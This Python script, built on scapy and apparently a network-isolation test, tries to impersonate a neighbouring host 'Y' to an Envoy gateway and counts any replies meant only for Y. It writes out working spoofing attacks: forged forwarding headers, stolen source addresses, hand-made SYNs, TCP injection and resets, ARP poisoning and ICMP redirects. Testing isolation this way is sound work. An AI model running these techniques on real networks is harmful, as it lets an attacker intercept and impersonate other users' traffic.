"""What a client tries, as root with NET_ADMIN and NET_RAW, from its own cable, to be taken for Y. Each line: what, and what
came of it. An answer that only Y may have holds the text ONLY-Y. Arguments: key=value.
  me= own address, gw= Envoy's address on my cable, ynet= Y's /28 (its first three bytes and a dot), ygw= Envoy's address on
  Y's cable, y= Y's address, svc= a service's address on the trusted network, sgw= / ogw= Envoy's there and on its way out"""
import logging, os, socket, subprocess, sys, time
logging.getLogger("scapy").setLevel(logging.ERROR)
from scapy.all import ARP, ICMP, IP, TCP, Ether, IPOption_LSRR, Raw, conf, get_if_hwaddr, getmacbyip, sendp, srp1, sniff, AsyncSniffer
a = dict(x.split("=", 1) for x in sys.argv[1:])
me, gw, ynet, ygw, y = a["me"], a["gw"], a["ynet"], a["ygw"], a["y"]
conf.verb = 0
leaks = 0

def sh(c):
    r = subprocess.run(c, shell=True, capture_output=True, text=True); return (r.stdout + r.stderr).strip()

IF = sh(f"ip -o -4 addr show | grep ' {me}/' | awk '{{print $2}}'")
NEVER = "ONLY-Y"

def say(what, got):
    global leaks
    bad = NEVER in got
    leaks += bad
    print(f"  {'LEAK ' if bad else 'no   '} {what}: {got[:110]!r}", flush=True)

def ask(ip, port, data, src=None, wait=1.2):
    try:
        s = socket.socket(); s.settimeout(wait)
        if src: s.bind((src, 0))
        s.connect((ip, port)); s.sendall(data); got = b""
        try:
            while b := s.recv(65536):
                got += b
                if b"\r\n\r\n" in got and len(got) > 300: break
        except TimeoutError: pass
        got = got.decode(errors="replace")
        return ("ONLY-Y " if NEVER in got else "") + (got.split("\r\n")[0] or "closed without a byte")
    except OSError as e: return f"no connection: {e}"

HTTP = lambda host: f"GET /secret HTTP/1.1\r\nHost: {host}\r\nx-caller: y\r\nX-Forwarded-For: {y}\r\nX-Real-IP: {y}\r\nForwarded: for={y}\r\nx-envoy-external-address: {y}\r\nConnection: close\r\n\r\n".encode()

def both(what, ip, src=None):
    say(f"{what}, HTTP", ask(ip, 80, HTTP("private"), src)); say(f"{what}, raw TCP", ask(ip, 5432, b"x", src))

print(f"  I am {me} on {IF}, uid {os.getuid()}, {sh('grep CapEff /proc/self/status')}, route: {sh('ip route | tr \"\\n\" \";\"')}")
ok = ask(gw, 80, HTTP("shared").replace(b"/secret", b"/mine")); print(f"  control: what I may have: {ok!r}")
both("as myself, at the gateway on my cable, with every header that names y", gw)
say("PROXY protocol v1 in front, naming y", ask(gw, 80, f"PROXY TCP4 {y} {gw} 1234 80\r\n".encode() + HTTP("private")))

print("  -- other addresses of the gateway, by a route over my cable")
for net in {ygw, a["sgw"], a["ogw"]}: sh(f"ip route replace {net}/32 dev {IF}")
both("at the gateway's address on y's cable", ygw); both("at its address on the trusted network", a["sgw"]); both("at its address on its way out", a["ogw"])
for what, ip, port in (("the service itself", a["svc"], 80), ("y itself", y, 80)):
    sh(f"ip route replace {ip}/32 via {gw} dev {IF}"); say(f"{what}, the gateway as my router", ask(ip, port, HTTP("private")))

print("  -- addresses of y's subnet given to myself")
for src, what in ((y, "y's own"), (ynet + "9", "a free one"), (ygw, "the gateway's own on y's cable")):
    r = sh(f"ip addr add {src}/32 dev {IF}")
    both(f"from {what}, {src}{' (' + r + ')' if r else ''}, at my gateway", gw, src); both(f"from {what}, at y's gateway", ygw, src)
    sh(f"ip addr del {src}/32 dev {IF}")
if a.get("outif"):
    sh(f"ip addr add {y}/32 dev {a['outif']}; ip route replace {a['ogw']}/32 via {a['outgw']} dev {a['outif']}")
    both("from y's address over my own way out, at the gateway's on its way out", a["ogw"], y); sh(f"ip addr del {y}/32 dev {a['outif']}; ip route del {a['ogw']}/32")
    sh(f"ip route replace {a['ogw']}/32 via {a['outgw']} dev {a['outif']}"); both("as myself over my own way out, at the gateway's on its way out", a["ogw"]); sh(f"ip route del {a['ogw']}/32")

print("  -- forged packets")
mac = getmacbyip(gw); mine = get_if_hwaddr(IF)
def syn(src, dst, port, opts=None):
    return srp1(Ether(dst=mac, src=mine) / IP(src=src, dst=dst, options=opts or []) / TCP(sport=40000 + int(time.time() * 100) % 20000, dport=port, flags="S", seq=1000), iface=IF, timeout=1)
r = syn(me, gw, 80); print(f"  control: a SYN made by hand with my own address: {'answered' if r and r.haslayer(TCP) else 'no answer'}")
for src, what in ((y, "y's"), (ynet + "9", "a free one of y's"), (gw, "the gateway's own"), ("127.0.0.1", "127.0.0.1")):
    for dst in (gw, ygw):
        r = syn(src, dst, 80); say(f"SYN from {what} to {dst}", "ONLY-Y: answered on my cable" if r is not None and r.haslayer(TCP) else "no answer on my cable")
r = syn(y, gw, 80, [IPOption_LSRR(routers=[me])]); say("SYN from y's, source-routed back over me", "ONLY-Y: answered" if r is not None and r.haslayer(TCP) else "no answer on my cable")

print("  -- a whole handshake in the dark and a request, 200 guesses; and y's open connection, if its numbers are told me")
if a.get("live"):  # sport:seq:ack of y's open raw connection, as the gateway expects them: more than any attacker knows
    sport, seq, ack = (int(x) for x in a["live"].split(":"))
    for _ in range(3): sendp(Ether(dst=mac, src=mine) / IP(src=y, dst=ygw) / TCP(sport=sport, dport=5432, flags="PA", seq=seq, ack=ack) / Raw(b"INJECTED\n"), iface=IF)
    sendp(Ether(dst=mac, src=mine) / IP(src=y, dst=ygw) / TCP(sport=sport, dport=5432, flags="R", seq=seq), iface=IF); print("  sent: data and a reset with the right numbers (run.sh looks what y's connection says)")

print("  -- ARP: I say that I have y's address, and the gateway's")
snoop = AsyncSniffer(iface=IF, filter="ip and not host " + me, store=True); snoop.start(); time.sleep(.3)
for ip in (y, ynet + "9", ygw, a["svc"], a["ogw"]):
    for _ in range(3):
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=mine) / ARP(op=2, hwsrc=mine, psrc=ip, hwdst=mac, pdst=gw), iface=IF); sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=mine) / ARP(op=1, hwsrc=mine, psrc=ip, pdst=gw), iface=IF)
sendp(Ether(dst=mac, src=mine) / IP(src=gw, dst=me) / ICMP(type=5, code=1, gw=me) / IP(src=gw, dst=a["svc"]) / TCP(), iface=IF)  # a redirect: "the service is over me"
sh(f"ip addr add {y}/32 dev {IF}"); both("from y's address after that", gw, y); time.sleep(float(a.get("listen", 3))); sh(f"ip addr del {y}/32 dev {IF}")
got = snoop.stop(); foreign = [p.summary() for p in got if p.haslayer(IP) and p[IP].dst != me and p[Ether].src != mine]
say("what the gateway sent over my cable to anybody else", "ONLY-Y " + "; ".join(foreign[:3]) if foreign else "nothing")
print(f"  {'LEAKS: %d' % leaks if leaks else 'nothing of y came through'}")
sys.exit(leaks > 0)
